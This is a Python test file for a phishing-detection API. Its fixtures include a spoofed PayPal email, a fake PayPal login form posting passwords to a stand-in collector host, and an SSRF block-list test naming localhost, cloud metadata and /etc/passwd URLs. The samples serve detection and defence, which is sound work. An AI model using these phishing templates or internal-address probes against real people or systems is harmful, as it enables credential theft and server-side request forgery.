import io
from fastapi.testclient import TestClient
from PIL import Image

from api.main import app
from modules.webpage_model.analyze import UnsafeURL, analyze_html, fetch_page
from modules.email_model.analyze import analyze_email

client = TestClient(app)

PHISH_EMAIL = """From: "PayPal Support" <help@secure-mail.xyz>
Reply-To: attacker@gmail.com
Subject: URGENT: Your account will be suspended
Content-Type: text/html

<html><body>Dear customer, verify your password within 24 hours.
<a href="http://paypal-secure-login.xyz/verify">www.paypal.com/login</a></body></html>"""

PHISH_PAGE = """<html><head><title>PayPal - Log in</title></head><body>
<form action="http://evil-collector.xyz/post"><input type="password" name="p"></form>
<iframe width="0" height="0" src="x"></iframe></body></html>"""


def test_email_flagged():
    r = analyze_email(PHISH_EMAIL)
    assert r["score"] > 0.8 and r["links"]


def test_benign_email_low():
    assert analyze_email("Hi Sam, lunch tomorrow at 1? See https://www.wikipedia.org/wiki/Pizza")["score"] < 0.35


def test_phishing_page_flagged():
    assert analyze_html(PHISH_PAGE, "http://paypal-verify.xyz/")["score"] > 0.8


def test_benign_page_low():
    html = "<html><head><title>Docs</title></head><body><a href='/a'>a</a><a href='/b'>b</a><a href='/c'>c</a><a href='/d'>d</a></body></html>"
    assert analyze_html(html, "https://python.org/")["score"] < 0.2


def test_ssrf_blocked():
    for u in ("http://127.0.0.1:8000/", "http://localhost/", "http://169.254.169.254/latest/meta-data/", "file:///etc/passwd"):
        try:
            fetch_page(u)
            assert False, u
        except UnsafeURL:
            pass


def test_api_all_inputs():
    buf = io.BytesIO(); Image.new("RGB", (80, 80), "white").save(buf, "PNG")
    r = client.post("/api/analyze", data={"url": "http://paypal-secure-login.xyz/verify", "email_text": PHISH_EMAIL, "fetch_page": "false"},
                    files={"image": ("a.png", buf.getvalue(), "image/png")})
    assert r.status_code == 200
    j = r.json()
    assert j["overall"]["verdict"] == "phishing"
    assert {"url", "email"} <= set(j["modules"])


def test_api_empty_rejected():
    assert client.post("/api/analyze", data={}).status_code == 400


def test_homepage_served():
    assert "PhishCheck" in client.get("/").text
